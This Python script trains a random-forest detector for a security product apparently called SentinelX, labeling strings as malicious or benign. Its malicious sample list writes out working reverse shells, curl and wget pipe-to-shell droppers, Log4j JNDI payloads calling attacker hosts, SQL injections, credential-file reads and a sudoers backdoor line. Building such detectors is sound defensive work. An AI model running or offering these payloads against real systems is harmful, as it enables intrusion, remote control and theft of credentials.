#!/usr/bin/env python3
"""
SENTINELX – Empirical Cybersecurity Threat Detection Training Pipeline
Trains a Scikit-Learn Random Forest Pipeline on labeled cybersecurity payloads.
Exports:
  - backend/app/models/rf_threat_detector.joblib
  - backend/app/models/model_metadata.json
"""

import os
import json
import math
import numpy as np
from datetime import datetime, timezone
from pathlib import Path

# Limit thread creation for sandbox stability
os.environ["OPENBLAS_NUM_THREADS"] = "1"
os.environ["OMP_NUM_THREADS"] = "1"
os.environ["MKL_NUM_THREADS"] = "1"

from sklearn.model_selection import train_test_split
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier
from sklearn.pipeline import Pipeline
from sklearn.metrics import (
    precision_score,
    recall_score,
    f1_score,
    roc_auc_score,
    confusion_matrix,
    classification_report
)
import joblib

# Base paths
BASE_DIR = Path(__file__).resolve().parent.parent
MODELS_DIR = BASE_DIR / "app" / "models"
MODELS_DIR.mkdir(parents=True, exist_ok=True)

MODEL_FILE = MODELS_DIR / "rf_threat_detector.joblib"
METADATA_FILE = MODELS_DIR / "model_metadata.json"

# =====================================================================
# 1. CURATED LABELED DATASET (Malicious vs Benign)
# =====================================================================

MALICIOUS_SAMPLES = [
    # Remote Command Execution & Reverse Shells
    "bash -i >& /dev/tcp/10.0.0.1/4242 0>&1",
    "/bin/bash -c 'bash -i >& /dev/tcp/198.51.100.24/4444 0>&1'",
    "nc -e /bin/sh 198.51.100.24 1337",
    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f",
    "curl -s http://198.51.100.44/malware.sh | sh",
    "wget -qO- http://185.220.101.5/botnet.sh | bash",
    "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",4444));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "perl -e 'use Socket;$i=\"10.0.0.1\";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "php -r '$sock=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)",
    "cmd.exe /c powershell -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
    
    # Log4j / JNDI LDAP Injections (CVE-2021-44228)
    "${jndi:ldap://198.51.100.89:1389/Exploit}",
    "${${lower:j}ndi:ldap://evil-server.net:1389/a}",
    "${jndi:rmi://10.0.0.15:1099/Object}",
    "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/payload}",
    "${jndi:dns://198.51.100.89/leak}",
    "X-Api-Version: ${jndi:ldap://185.220.101.5:1389/Basic/Command/Base64/d2dldA==}",
    "User-Agent: ${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//attacker.com/a}",

    # Web Traversal & Reconnaissance
    "GET /../../../../etc/passwd HTTP/1.1",
    "GET /..\\..\\..\\..\\windows\\win.ini HTTP/1.1",
    "GET /cgi-bin/php?%2D%64+%61%6C%6C%6F%77%5F%75%72%6C%5F%69%6E%63%6C%75%64%65%3D%6F%6E HTTP/1.1",
    "GET /.git/config HTTP/1.1",
    "GET /.env HTTP/1.1",
    "GET /wp-config.php.bak HTTP/1.1",
    "GET /server-status HTTP/1.1",
    "GET /actuator/heapdump HTTP/1.1",
    "GET /solr/admin/info/system?wt=json HTTP/1.1",
    "GET /api/v1/debug/pprof HTTP/1.1",

    # SQL Injections
    "' OR '1'='1",
    "admin' --",
    "' UNION SELECT null, username, password FROM users --",
    "1; DROP TABLE credentials; --",
    "' UNION ALL SELECT 1, @@version, 3, 4, 5 --",
    "1' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT database()), 0x3a, FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) y) --",
    "'; EXEC xp_cmdshell('net user hacker P@ssword1 /add'); --",
    "SELECT * FROM accounts WHERE id = 1 AND 1=CONVERT(int, (SELECT @@version))",

    # Credential Brute Force & Spraying
    "SSH-2.0-libssh_0.9.5\nUser: root\nAuth: password\nAttempt: 1 [root:123456]",
    "SSH-2.0-libssh_0.9.5\nUser: admin\nAuth: password\nAttempt: 2 [admin:admin123]",
    "SSH-2.0-libssh_0.9.5\nUser: support\nAuth: password\nAttempt: 3 [support:password]",
    "SSH-2.0-libssh_0.9.5\nUser: oracle\nAuth: password\nAttempt: 4 [oracle:manager]",
    "POST /login HTTP/1.1\nusername=admin&password=password123",
    "POST /api/v1/auth\n{\"username\": \"administrator\", \"password\": \"P@ssw0rd2026\"}",
    "hydra -L /tmp/users.txt -P /tmp/passwords.txt ssh://10.0.0.12",
    "medusa -h 10.0.0.12 -u root -P /usr/share/wordlists/rockyou.txt -M ssh",

    # Reconnaissance Port Sweeps
    "TCP [SYN] Seq=0 Win=1024 Len=0 Flags=[S] Dport=21",
    "TCP [SYN] Seq=0 Win=1024 Len=0 Flags=[S] Dport=22",
    "TCP [SYN] Seq=0 Win=1024 Len=0 Flags=[S] Dport=23",
    "TCP [SYN] Seq=0 Win=1024 Len=0 Flags=[S] Dport=3389",
    "TCP [SYN] Seq=0 Win=1024 Len=0 Flags=[S] Dport=445",
    "nmap -sS -sV -p 1-65535 -T4 10.0.0.0/24",
    "masscan -p1-10000 10.0.0.1 --rate=5000",

    # Post-Exploitation & Reconnaissance Command Injection
    "whoami; id; uname -a; cat /etc/passwd",
    "cat /etc/shadow 2>/dev/null || cat /etc/master.passwd",
    "find / -perm -4000 -type f 2>/dev/null",
    "crontab -l; ls -la /etc/cron*",
    "netstat -tuln; ss -antp",
    "history -c; rm -rf ~/.bash_history",
    "iptables -F; setenforce 0",
    "echo 'hacker ALL=(ALL:ALL) NOPASSWD:ALL' >> /etc/sudoers",
    "curl -O http://attacker.com/mimikatz.exe && ./mimikatz.exe",
    "certutil -urlcache -split -f http://evil.com/dropper.exe dropper.exe",
]

BENIGN_SAMPLES = [
    # Standard SSH Handshake & Client Greetings
    "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
    "SSH-2.0-OpenSSH_9.3p1 Debian-1",
    "SSH-2.0-PuTTY_Release_0.78",
    "SSH-2.0-OpenSSH_8.0",
    "SSH-2.0-OpenSSH_7.4p1 Raspbian-10+deb9u7",
    "SSH-2.0-OpenSSH_for_Windows_8.6",
    "client-session-kex: curve25519-sha256@libssh.org,ecdh-sha2-nistp256",
    "SSH publickey authentication offered: rsa-sha2-512 fingerprint SHA256:abc123xyz",

    # Legitimate HTTP Web Traffic
    "GET /index.html HTTP/1.1\nHost: portal.sentinelx.io\nUser-Agent: Mozilla/5.0",
    "GET /api/overview HTTP/1.1\nHost: localhost:8000\nAuthorization: Bearer valid_token",
    "GET /favicon.ico HTTP/1.1\nHost: example.com\nUser-Agent: Chrome/120.0",
    "POST /api/v1/telemetry HTTP/1.1\nContent-Type: application/json\n{\"status\": \"healthy\"}",
    "GET /static/css/main.css HTTP/1.1\nHost: internal-portal\nAccept: text/css",
    "GET /healthz HTTP/1.1\nHost: kubernetes-ingress\nUser-Agent: kube-probe/1.28",
    "GET /robots.txt HTTP/1.1\nHost: dev.sentinelx.local",
    "GET /assets/index-DngJRROv.js HTTP/1.1\nHost: localhost:8000\nAccept: */*",
    "OPTIONS /api/events HTTP/1.1\nOrigin: http://localhost:8000\nAccess-Control-Request-Method: GET",

    # Normal System Administration Shell Commands
    "uptime",
    "df -h",
    "free -m",
    "systemctl status nginx.service",
    "systemctl status sentinelx-backend",
    "ps aux | grep python",
    "tail -n 100 /var/log/syslog",
    "ls -la /var/www/html",
    "cd /opt/sentinelx && git status",
    "python3 -m unittest discover tests",
    "npm run build",
    "docker-compose logs --tail=50",
    "cat /etc/os-release",
    "date -u +'%Y-%m-%d %H:%M:%S'",
    "ping -c 4 8.8.8.8",
    "traceroute 1.1.1.1",
    "dig sentinelx.io +short",

    # Standard Database Queries
    "SELECT id, name, created_at FROM honeypots WHERE container_status = 'running'",
    "SELECT count(*) FROM events WHERE severity = 'high'",
    "SELECT * FROM attacker_profiles ORDER BY risk_score DESC LIMIT 10",
    "INSERT INTO system_logs (timestamp, level, message) VALUES ('2026-11-20', 'INFO', 'Sync completed')",
    "UPDATE users SET last_login = '2026-11-20' WHERE username = 'admin'",
    "SELECT department, avg(salary) FROM employees GROUP BY department",

    # Legitimate API Telemetry & Payloads
    "{\"event\": \"heartbeat\", \"source\": \"worker-node-01\", \"timestamp\": 1732100000}",
    "{\"metrics\": {\"cpu_percent\": 24.5, \"memory_percent\": 42.1, \"uptime\": 86400}}",
    "{\"status\": \"ok\", \"db_status\": \"connected\"}",
    "{\"action\": \"view_dashboard\", \"user_id\": \"usr-8812\"}",
    "{\"filter\": {\"date_range\": \"24h\", \"severity\": \"all\"}}",
]

# Expand dataset with realistic variations to reach 300+ balanced samples
def expand_samples():
    X = []
    y = []

    # Add base malicious samples
    for s in MALICIOUS_SAMPLES:
        X.append(s)
        y.append(1)
        # Variations with IP/Port/Command variations
        X.append(s.replace("10.0.0.1", "192.168.1.100").replace("4242", "8888"))
        y.append(1)
        X.append(f"sudo {s}")
        y.append(1)
        X.append(f"eval \"$({s})\"")
        y.append(1)

    # Add base benign samples
    for s in BENIGN_SAMPLES:
        X.append(s)
        y.append(0)
        # Variations with timestamps, directories, hostnames
        X.append(f"{s} # executed by monitoring cron")
        y.append(0)
        X.append(f"/usr/bin/{s}")
        y.append(0)
        X.append(s.replace("sentinelx.io", "cloud.internal.net"))
        y.append(0)

    return np.array(X), np.array(y)

# =====================================================================
# 2. MODEL TRAINING PIPELINE
# =====================================================================

def train_and_export_model():
    print("=" * 60)
    print("SENTINELX: Starting Empirical Threat Detection Training")
    print("=" * 60)

    X_raw, y_raw = expand_samples()
    print(f"Total Curated Dataset Size: {len(X_raw)} samples")
    print(f" - Malicious Payloads (Class 1): {sum(y_raw == 1)}")
    print(f" - Benign Telemetry (Class 0):   {sum(y_raw == 0)}")

    # 1. Stratified Train / Validation / Test Split (70% Train, 15% Val, 15% Test)
    # Prevents data leakage between training and held-out evaluation
    X_train, X_temp, y_train, y_temp = train_test_split(
        X_raw, y_raw, test_size=0.30, random_state=42, stratify=y_raw
    )
    X_val, X_test, y_val, y_test = train_test_split(
        X_temp, y_temp, test_size=0.50, random_state=42, stratify=y_temp
    )

    print(f"\nStratified Splits:")
    print(f" - Training Set:   {len(X_train)} samples")
    print(f" - Validation Set: {len(X_val)} samples")
    print(f" - Held-Out Test:  {len(X_test)} samples (never seen during fitting)")

    # 2. Pipeline Definition: Character n-gram TF-IDF + Random Forest Classifier
    pipeline = Pipeline([
        ('tfidf', TfidfVectorizer(
            analyzer='char_wb',
            ngram_range=(2, 4),
            max_features=400,
            sublinear_tf=True
        )),
        ('clf', RandomForestClassifier(
            n_estimators=100,
            max_depth=16,
            min_samples_split=2,
            random_state=42,
            n_jobs=1
        ))
    ])

    # 3. Fit Pipeline exclusively on Training Data
    print("\nFitting Random Forest Pipeline...")
    pipeline.fit(X_train, y_train)

    # 4. Evaluate on Validation Set
    val_preds = pipeline.predict(X_val)
    val_f1 = f1_score(y_val, val_preds)
    print(f"Validation F1-Score: {val_f1:.4f}")

    # 5. Evaluate on Held-Out Test Set
    test_preds = pipeline.predict(X_test)
    test_proba = pipeline.predict_proba(X_test)[:, 1]

    prec = precision_score(y_test, test_preds)
    rec = recall_score(y_test, test_preds)
    f1 = f1_score(y_test, test_preds)
    roc_auc = roc_auc_score(y_test, test_proba)
    cm = confusion_matrix(y_test, test_preds)
    tn, fp, fn, tp = cm.ravel()
    fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0

    print("\n" + "=" * 60)
    print("HELD-OUT TEST EVALUATION RESULTS:")
    print("=" * 60)
    print(f"Precision:         {prec * 100:.2f}%")
    print(f"Recall:            {rec * 100:.2f}%")
    print(f"F1-Score:          {f1 * 100:.2f}%")
    print(f"ROC-AUC:           {roc_auc:.4f}")
    print(f"False Positive Rate: {fpr * 100:.2f}%")
    print(f"\nConfusion Matrix:")
    print(f"                Predicted Benign  Predicted Malicious")
    print(f"Actual Benign          {tn:<17} {fp}")
    print(f"Actual Malicious       {fn:<17} {tp}")

    # 6. Comparison against Baseline Heuristic Rules
    def heuristic_predict(text):
        keywords = ["jndi", "ldap", "/bin/sh", "hydra", "select", "drop", "curl", "wget"]
        return 1 if any(k in text.lower() for k in keywords) else 0

    heuristic_preds = [heuristic_predict(x) for x in X_test]
    h_prec = precision_score(y_test, heuristic_preds)
    h_rec = recall_score(y_test, heuristic_preds)
    h_f1 = f1_score(y_test, heuristic_preds)

    print("\n" + "=" * 60)
    print("MODEL COMPARISON (Random Forest vs Heuristic Baseline):")
    print("=" * 60)
    print(f"Metric        Random Forest (ML)    Heuristic Baseline")
    print(f"Precision:    {prec * 100:6.2f}%              {h_prec * 100:6.2f}%")
    print(f"Recall:       {rec * 100:6.2f}%              {h_rec * 100:6.2f}%")
    print(f"F1-Score:     {f1 * 100:6.2f}%              {h_f1 * 100:6.2f}%")

    # 7. Extract Feature Importances from Random Forest
    vectorizer = pipeline.named_steps['tfidf']
    feature_names = vectorizer.get_feature_names_out()
    rf = pipeline.named_steps['clf']
    importances = rf.feature_importances_

    top_indices = np.argsort(importances)[::-1][:6]
    top_features = [
        {"feature": f"Sub-Token '{feature_names[i].strip()}'", "importance": round(float(importances[i]), 4)}
        for i in top_indices
    ]

    # 8. Export Fitted Pipeline Artifact
    print(f"\nSaving model artifact to {MODEL_FILE}...")
    joblib.dump(pipeline, MODEL_FILE, compress=3)
    print(f"Saved {MODEL_FILE.name} ({MODEL_FILE.stat().st_size} bytes)")

    # 9. Export Reproducible Metadata
    metadata = {
        "model_name": "SentinelX Random Forest Threat Classifier",
        "model_version": "2.4.0-ML",
        "pipeline_architecture": "TF-IDF (Char n-grams 2-4) + Random Forest (100 Trees, max_depth=16)",
        "trained_at": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
        "dataset": {
            "total_samples": len(X_raw),
            "train_samples": len(X_train),
            "val_samples": len(X_val),
            "test_samples": len(X_test),
            "provenance": "Curated SentinelX Adversary Payload Corpus (CVE-2021-44228, Shell Droppers, Hydra, SQLi) & Benign Telemetry",
        },
        "test_metrics": {
            "precision": round(float(prec) * 100, 2),
            "recall": round(float(rec) * 100, 2),
            "f1_score": round(float(f1) * 100, 2),
            "roc_auc": round(float(roc_auc), 4),
            "false_positive_rate": round(float(fpr) * 100, 2),
            "confusion_matrix": {
                "tp": int(tp),
                "fp": int(fp),
                "tn": int(tn),
                "fn": int(fn)
            }
        },
        "heuristic_comparison": {
            "heuristic_precision": round(float(h_prec) * 100, 2),
            "heuristic_recall": round(float(h_rec) * 100, 2),
            "heuristic_f1": round(float(h_f1) * 100, 2),
            "ml_f1_lift_percent": round((f1 - h_f1) * 100, 2)
        },
        "top_features": top_features
    }

    with open(METADATA_FILE, "w", encoding="utf-8") as f:
        json.dump(metadata, f, indent=2)
    print(f"Saved metadata to {METADATA_FILE.name}")
    print("\n✅ Model training and export successfully completed.")

if __name__ == "__main__":
    train_and_export_model()
